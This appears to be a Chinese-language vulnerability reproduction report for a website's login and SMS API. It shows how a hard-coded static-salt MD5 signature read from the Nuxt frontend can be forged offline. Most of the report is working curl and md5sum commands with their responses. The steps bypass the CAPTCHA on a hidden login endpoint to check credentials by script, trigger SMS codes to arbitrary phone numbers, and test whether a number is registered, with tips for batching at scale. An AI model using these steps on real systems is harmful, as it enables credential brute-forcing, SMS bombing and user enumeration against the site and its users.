# 站群登录/短信接口：验证码不校验 + 静态盐 MD5 sign 可离线伪造

## 0. 结论

目标为 Nuxt 前端 + `/api/prod-api/*` 后端。前端生产 chunk 中硬编码：

- 验证码常量 `code:"***---+++"`、`uuid:"cabc1ec3d3da42d9970888edcdc343d7"`（所有访客相同，属公开前端常量，不是密钥）
- 登录签名 `sign = MD5(username + ",.!" + password)`，纯客户端静态盐，无服务端密钥
- 短信签名 `sign = MD5(phone + ",.!")`

前端实际登录调用 `/api/prod-api/auth/login/hone`。该接口**完全不校验 code/uuid**，只校验 sign；而 sign 可离线计算 ⇒ 无需验证码即可做用户名/口令校验（凭据强度验证、弱口令验证）。

匿名短信接口 `/api/prod-api/home/user/code/{phone}/{sign}` 与 `/api/prod-api/home/user/codewjmm/{phone}/{sign}` 采信同一静态盐签名 ⇒ 可对任意手机号伪造发码请求。

## 1. 前置条件

- 目标可达（可挂 Cloudflare），无需账号/Cookie/Token。
- 能从公开前端 chunk 读取签名规则（路径 hash 随构建变化，别写死）。
- 本机有 `curl` 与 `md5sum`（或任意 MD5 实现）。

## 2. 复现步骤

### Step 0 从公开 chunk 取签名规则
```bash
T=https://<TARGET>
curl -s "$T/" -o index.html
grep -oE '/_nuxt/[A-Za-z0-9_.-]+\.js' index.html | sort -u   # 登录页 chunk（实测 /_nuxt/CsVgjflb.js，58112B）
curl -s "$T/_nuxt/<chunk>.js" -o login.js
grep -oE 'code:"[^"]*",uuid:"[^"]*"' login.js
grep -oE 'concat\([^)]*",\.\!"\)' login.js
grep -oE '/prod-api/auth/login/hone' login.js
```
判据：chunk 同时出现 `code/uuid` 常量、`,.!` 盐、`auth/login/hone`。

### Step 1 计算 sign 并调用旁路登录（不带任何验证码字段）
```bash
USER='zz_nonexist_17426'; PASS='Rnd9283QpX'
SIGN=$(printf '%s' "${USER},.!${PASS}" | md5sum | awk '{print $1}')
# 实测 md5("zz_nonexist_17426,.!Rnd9283QpX") = 418eded321e2457893e1c2bb0ee50465
curl -s -X POST "$T/api/prod-api/auth/login/hone" \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"$USER\",\"password\":\"$PASS\",\"sign\":\"$SIGN\"}"
```
阳性判据：返回 `{"code":500,"msg":"用户名或密码错误"}` —— 签名校验已通过、服务端进入凭据核对。

### Step 2 阴性对照（证明不是接口无校验）
```bash
curl -s -X POST "$T/api/prod-api/auth/login/hone" -H 'Content-Type: application/json' \
  -d '{"username":"zz_nonexist_17426","password":"Rnd9283QpX","code":"1234","uuid":"00000000000000000000000000000000","sign":"00000000000000000000000000000000"}'
# → {"code":500,"msg":"'zz_nonexist_17426'验证签名失败"}
```

### Step 3 主登录口对照（说明缺陷只在旁路 /hone）
```bash
curl -s -X POST "$T/api/prod-api/auth/login" -H 'Content-Type: application/json' \
  -d '{"username":"zz_nonexist_17426","password":"Rnd9283QpX","code":"","uuid":"","sign":""}'
# → {"code":500,"msg":"验证码不能为空"}；填假 uuid → "验证码已失效"
```

### Step 4 短信接口签名伪造（日常验证一律用非法号，零成本）
```bash
PHONE='00000000000'
SSIGN=$(printf '%s' "${PHONE},.!" | md5sum | awk '{print $1}')
# 实测 md5("00000000000,.!") = 56936c3256c3e9801b62e539b1201125
curl -s "$T/api/prod-api/home/user/codewjmm/$PHONE/$SSIGN"
# → {"msg":"'00000000000'手机号不存在","code":500}  ← 签名闸已过，进入号码存在性判断
curl -s "$T/api/prod-api/home/user/code/$PHONE/$SSIGN"
# → {"msg":"操作成功","code":200,"data":-1}        ← 发码接口接受伪造签名
# 对照：改任意 1 位 sign → {"msg":"'00000000000'验证签名失败","code":500}
```

### Step 5 真实号码的一次性确认（可选，会产生真实短信，只打一次）
```bash
PHONE='1xxxxxxxxxx'          # E.164 无 + 号，前端原样拼接
SSIGN=$(printf '%s' "${PHONE},.!" | md5sum | awk '{print $1}')
curl -s "$T/api/prod-api/home/user/code/$PHONE/$SSIGN" \
  -H 'Accept: application/json, text/plain, */*'      # 不带 Authorization / Cookie
# → HTTP/2 200 {"msg":"操作成功","code":200,"data":1}   ← 真实号真的进入下发分支
# 响应体仅约 42 字节，不含验证码 ⇒ 无法据此完成注册，价值在滥用与 oracle
curl -s "$T/api/prod-api/home/user/codewjmm/$PHONE/$SSIGN"
# → {"msg":"'<phone>'手机号不存在","code":500}        ← 该号未注册；codewjmm 即注册状态 oracle
```

## 3. 判据汇总

| 步骤 | 阳性 | 阴性对照 |
|---|---|---|
| /hone 登录 | 错口令时回「用户名或密码错误」 | 错 sign 回「验证签名失败」 |
| 主登录口 | 空 code 回「验证码不能为空」 | —— |
| 短信 code | 200「操作成功」+ data:1(真实号)/-1(构造号) | 错 sign 回「验证签名失败」 |
| 短信 codewjmm | 500「手机号不存在」=未注册 | 已注册号走下发分支 |

## 4. 影响

- 登录口无验证码 → 可脚本化凭据强度验证（注意锁定与频控，先小样本）。
- 短信口匿名可对任意号码触发验证码下发（短信轰炸/成本消耗），且 codewjmm 回「手机号不存在」构成匿名号码存在性 oracle（可批量判定某号码是否注册）。
- 验证码本身不在任何响应中回显，故不能仅靠本缺陷完成注册接管；要往上打需另找验证码泄露/可爆破点（4 位码 + 无失败计数）。

## 5. 失败常见原因

- **只打了 `/auth/login`**：该口验证码有效，必须打 `/auth/login/hone`（从前端 chunk 里找实际调用路径，别猜）。
- **sign 拼错**：分隔符是 `,.!`（逗号+点+感叹号），计算时用 `printf` 而不是 `echo`，避免尾随换行改变 MD5。
- **chunk 路径写死**：hash 随构建变化，先 grep index.html。
- **经代理造成假象**：本机有 HTTP 代理时先 `--noproxy '*'` 复核一次，避免代理页/改包。
- **号码格式**：短信接口按原样拼接手机号，带 `+`、空格或国码写法不同都会算出不同 sign；先在一组已知能通的号码上定型，再批量。